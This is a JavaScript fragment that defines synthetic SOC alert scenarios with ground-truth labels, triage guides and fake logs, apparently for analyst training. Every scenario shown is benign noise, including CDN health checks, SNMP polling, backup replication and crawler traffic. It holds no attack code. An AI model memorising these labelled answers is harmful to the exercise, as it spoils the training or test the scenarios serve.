    description: `An external IP probes www.corp.example every 30 seconds with HEAD requests — a CDN edge health check on the documented schedule, from the provider published probe range.`,
    srcIP: extIp, dstIP: intIp(ctx), srcPort: eport(), dstPort: 443, protocol: 'HTTPS',
    hostname: 'www-prod-01', username: 'n/a',
    rawLog: `{"ts":"${logTs(2)}","src":"${extIp}","probe":"HEAD /","interval_s":30,"source_range":"CDN provider published probe list","vendor_doc":"status page monitoring section","pattern_age":"running ${rr(90, 700)}d"}`,
    mitreId: 'T1046', mitreName: 'Network Service Discovery', mitreTactic: 'Discovery',
    groundTruth: 'Benign True Positive',
    triageGuide: 'The source range is published by the CDN vendor — match the IP against their probe list before escalating. A scanner on a 30-second cadence from a known vendor range is monitoring, not recon.',
    why: 'Recon rules fire on repetitive probing; health checks ARE repetitive probing, from an authorized actor. The published source range is the difference and it is checkable in one lookup.',
    actions: ['Verify the source against the CDN probe-range list', 'Confirm the cadence matches the documented check', 'Add the vendor range to the recon-rule exception list'],
    enrichment: enrichmentFor('clean'),
    }
  }),
  mk('noise-monitor-polling', 'Operations', 'NDR', 'Low', 6, (ctx) => {
    const hitCount = rr(50,300)
    const eventCount = rr(500,3000)
    const tinyCount = rr(1,5)
    return {
    type: 'Operations', source: 'NDR', severity: 'Low',
    title: 'Monitoring platform polling every switch port (SNMP burst)',
    description: `The monitoring server polled ${hitCount} devices with ${eventCount} SNMP GETs in a ${tinyCount}-minute window — the metric cycle from the registered monitoring host, on the configured community strings, matching the poll schedule.`,
    srcIP: intIp(ctx), dstIP: intIp(ctx, 'second'), srcPort: eport(), dstPort: 161, protocol: 'UDP',
    hostname: 'monitoring-01', username: 'svc-snmp',
    rawLog: `{"ts":"${logTs(5)}","src":"monitoring-01 (registered)","gets":${eventCount},"devices":${hitCount},"oids":"ifTable, cpu, mem (standard MIBs)","community":"configured strings","schedule":"every ${tinyCount} min","duration":"consistent with prior cycles"}`,
    mitreId: 'T1046', mitreName: 'Network Service Discovery', mitreTactic: 'Discovery',
    groundTruth: 'Benign True Positive',
    triageGuide: 'SNMP sweeps look like discovery until you check the source: a registered monitoring host on a schedule with standard OIDs is the observability stack. Verify the source registration and close.',
    why: 'The monitoring system is the noisiest legitimate scanner on any network — full-device polls on tight cycles. Source registration plus standard OIDs plus schedule match form the benign fingerprint.',
    actions: ['Verify the source is the registered monitoring host', 'Match the poll schedule and OIDs', 'Add the monitor to discovery-rule exceptions'],
    enrichment: enrichmentFor('clean'),
    }
  }),
  mk('noise-backup-replication', 'Operations', 'NDR', 'Low', 6, (ctx) => {
    const victimHost = intHost(ctx)
    const eventCount = rr(200,2000)
    return {
    type: 'Operations', source: 'NDR', severity: 'Low',
    title: 'Nightly backup replication to the DR site (bulk transfer)',
    description: `${victimHost} sent ${eventCount} GB to the DR-site replication target over the backup VLAN between 01:00 and 05:00 — the nightly job, encrypted tunnel to the documented DR range, matching the backup console job size history.`,
    srcIP: intIp(ctx), dstIP: extPick(ctx), srcPort: eport(), dstPort: 10000, protocol: 'TCP',
    hostname: victimHost, username: 'svc-backup',
    rawLog: `{"ts":"${logTs(120)}","src":"${victimHost}","vlan":"backup","volume_gb":${eventCount},"window":"01:00-05:00","destination":"DR range (documented)","tunnel":"encrypted replication protocol","job_history":"sizes match prior runs ±10%"}`,
    mitreId: 'T1048', mitreName: 'Exfiltration Over Alternative Protocol', mitreTactic: 'Exfiltration',
    groundTruth: 'Benign True Positive',
    triageGuide: 'Bulk offsite transfer that matches the documented DR target, backup VLAN, job size history, and schedule is replication. An unexpected destination or size deviation is what would make it exfiltration.',
    why: 'Exfil rules alert on volume; backups ARE volume. The destination (documented DR range) and consistency with job history are the only reliable discriminators.',
    actions: ['Verify the destination is the documented DR range', 'Compare volume against job size history', 'Confirm the backup VLAN and schedule context'],
    enrichment: enrichmentFor('clean'),
    }
  }),
  mk('noise-software-updates', 'Operations', 'NDR', 'Low', 7, (ctx) => {
    const hitCount = rr(100,900)
    const hitCount2 = rr(50,400)
    const tinyCount = rr(2,6)
    return {
    type: 'Operations', source: 'NDR', severity: 'Low',
    title: 'Fleet-wide update downloads (patch-release surge)',
    description: `${hitCount} workstations downloaded ${hitCount2} MB each from vendor update CDNs in the ${tinyCount}-hour window after the monthly patch release — the update surge to signed binaries from known vendor endpoints.`,
    srcIP: intIp(ctx), dstIP: extPick(ctx), srcPort: eport(), dstPort: 443, protocol: 'HTTPS',
    hostname: wsHost(ctx), username: 'SYSTEM',
    rawLog: `{"ts":"${logTs(180)}","hosts":${hitCount},"dst":"vendor update CDNs (published endpoints)","per_host_mb":${hitCount2},"binaries":"signed (vendor catalogs)","window":"post-patch-release ${tinyCount}h","agent":"managed update client"}`,
    mitreId: 'T1105', mitreName: 'Ingress Tool Transfer', mitreTactic: 'Command and Control',
    groundTruth: 'Benign True Positive',
    triageGuide: 'Update surges mimic C2 payload pushes in volume but not in shape: many hosts pulling the SAME signed packages from published vendor endpoints. Verify endpoint and signature, then tune.',
    why: 'The mass-download rule exists for payload distribution; patch distribution is its benign twin. Published endpoints, vendor signatures, and the patch-calendar timing close it.',
    actions: ['Verify destinations against vendor published endpoints', 'Confirm binaries carry vendor signatures', 'Expect recurrence monthly; tune the rule accordingly'],
    enrichment: enrichmentFor('clean'),
    }
  }),
  mk('noise-vpn-reconnect-storm', 'Operations', 'IAM', 'Medium', 6, (ctx) => {
    const hitCount = rr(300,1500)
    const smallCount = rr(3,10)
    return {
    type: 'Operations', source: 'IAM', severity: 'Medium',
    // v63.2 content-leak fix: the base states the SYMPTOM only (a
    // synchronized reconnect burst). WHICH benign cause applies (carrier
    // recovery / gateway restart / DHCP renew) is the variant's story,
    // patched in with its own evidence — one cause per alert.
    title: 'Synchronized VPN reconnect burst',
    description: `${hitCount} VPN sessions re-established within ${smallCount} minutes — a synchronized burst of reconnections from the SAME users, devices, and endpoints as the pre-burst session list. The gateway logged what preceded the burst; read the error and event history before deciding what caused it.`,
    srcIP: extPick(ctx), dstIP: intIp(ctx), srcPort: eport(), dstPort: 443, protocol: 'TCP',
    hostname: 'vpn-gateway', username: `${hitCount} users`,
    rawLog: `{"ts":"${logTs(8)}","event":"vpn_reconnect_burst","sessions":${hitCount},"window_min":${smallCount},"user_set":"identical to pre-burst roster","devices":"known (previously connected)","endpoints":"same as prior sessions"}`,
    mitreId: 'T1078', mitreName: 'Valid Accounts', mitreTactic: 'Defense Impairment',
    groundTruth: 'False Positive',
    triageGuide: 'Compare the reconnecting user and device set with the pre-outage roster: identical set plus carrier-error history equals recovery storm. A credential attack would show NEW sources and AUTH failures, not carrier errors.',
    why: 'Volume spikes look like attacks until the error codes are read: carrier-path failures preceding a synchronized reconnect is physics, not adversaries. The unchanged roster is the closing evidence.',
    actions: ['Diff the reconnect roster against pre-outage sessions', 'Confirm carrier errors (not auth) caused the drops', 'Close as infrastructure recovery'],
    enrichment: enrichmentFor('clean'),
    }
  }),
  mk('noise-crawler-bot', 'Operations', 'WAF', 'Low', 6, (ctx) => {
    const eventCount = rr(500,5000)
    return {
    type: 'Operations', source: 'WAF', severity: 'Low',
    title: 'Search-engine crawler traffic on the public site',
    description: `A verified crawler (reverse-DNS validated to the vendor crawl ranges) requested ${eventCount} pages — normal indexing volume for the site map, robots.txt respected, no auth pages touched.`,
    srcIP: extPick(ctx), dstIP: intIp(ctx), srcPort: eport(), dstPort: 443, protocol: 'HTTPS',
    hostname: 'www-prod-01', username: 'n/a',
    rawLog: `{"ts":"${logTs(40)}","ua":"Googlebot","reverse_dns":"crawl-66-249-*.googlebot.com (validated)","requests":${eventCount},"robots_txt":"respected","auth_pages":"none touched","rate":"polite (1-2 req/s)"}`,
    mitreId: 'T1595.002', mitreName: 'Active Scanning: Vulnerability Scanning', mitreTactic: 'Reconnaissance',
    groundTruth: 'Benign True Positive',
    triageGuide: 'Validate the crawler by reverse DNS (spoofed user agents are trivial) — validated vendor crawl ranges at polite rates respecting robots.txt are indexing, not scanning. Only unverified bots deserve escalation.',
    why: 'Crawlers and scanners send identical HTTP GET patterns; the discriminator is identity (reverse-DNS validation) and behavior (robots.txt, polite rate, no auth probing).',
    actions: ['Validate reverse DNS to the vendor crawl range', 'Confirm robots.txt compliance and rate', 'Keep the validation step in the rule (UA alone is not proof)'],
    enrichment: enrichmentFor('clean'),
    }
  }),
  mk('noise-internal-loadtest', 'Operations', 'WAF', 'Medium', 5, (ctx) => {
    const eventCount = rr(500,5000)
    return {
    type: 'Operations', source: 'WAF', severity: 'Medium',
    title: 'Internal load test hammering the staging environment',
    description: `${eventCount} requests per second against staging.corp.example from the performance-test rig — a change ticket authorizes the window, the target is staging (not prod), and the traffic pattern is the k6 profile.`,
    srcIP: intIp(ctx), dstIP: intIp(ctx, 'second'), srcPort: eport(), dstPort: 443, protocol: 'HTTPS',
    hostname: 'staging-app', username: 'svc-perf',
    rawLog: `{"ts":"${logTs(20)}","src":"perf-rig-01 (internal)","dst":"staging.corp.example","rps":${eventCount},"ticket":"PERF-${rr(100, 999)}","window":"scheduled 2h","profile":"k6 scenario steady-ramp","target_env":"staging (prod untouched)"}`,
    mitreId: 'T1499', mitreName: 'Endpoint Denial of Service', mitreTactic: 'Impact',
    groundTruth: 'Benign True Positive',
    triageGuide: 'The alert pattern IS a DoS shape — the verdict is authorization: internal rig plus staging target plus ticketed window. Verify the ticket and that prod saw none of the load.',
    why: 'A load test is a scheduled, authorized DoS against a non-production target. The rule must keep firing; the ticket and the target environment are what close it.',
    actions: ['Verify the PERF ticket and window', 'Confirm the target is staging only', 'Close citing the ticket; note the rig IP for future windows'],
    enrichment: enrichmentFor('clean'),
    }
  }),
  mk('noise-dns-misconfig', 'Operations', 'NDR', 'Medium', 5, (ctx) => {
    const eventCount = rr(200,2000)
    return {
    type: 'Operations', source: 'NDR', severity: 'Medium',
    title: 'DNS misconfiguration sending an NXDOMAIN flood for one name',
    description: `The resolver is answering ${eventCount} queries per minute with NXDOMAIN for a single stale printer search domain — a DHCP option on the printer VLAN hands out the stale suffix, and every printer lookup appends it. High-volume DNS, one name, pure misconfiguration.`,
    srcIP: intIp(ctx), dstIP: '10.0.1.53', srcPort: eport(), dstPort: 53, protocol: 'UDP',
    hostname: intHost(ctx), username: 'n/a',
    rawLog: `{"ts":"${logTs(15)}","qname":"printer.corp-stale.example","qtype":"A","rate_per_min":${eventCount},"answer":"NXDOMAIN","source_vlan":"printer","cause":"DHCP option 119 stale search domain","single_qname":true,"entropy":"low"}`,
    mitreId: 'T1071.004', mitreName: 'Application Layer Protocol: DNS', mitreTactic: 'Command and Control',
    groundTruth: 'False Positive',
    triageGuide: 'DNS-tunneling rules alert on volume and entropy; this is volume with ONE low-entropy name, which is a config bug. Check the DHCP scope search domain, fix the option, and the flood stops.',
    why: 'The discriminator between tunneling and misconfig is the name structure: tunnels use high-entropy random subdomains, config bugs repeat one stale name perfectly. Entropy metrics close this in one look.',
    actions: ['Check entropy: single repeated qname equals misconfig', 'Fix the stale search domain on the printer VLAN', 'Close as configuration; verify the flood stops'],
    enrichment: enrichmentFor('clean'),
    }
  }),
]
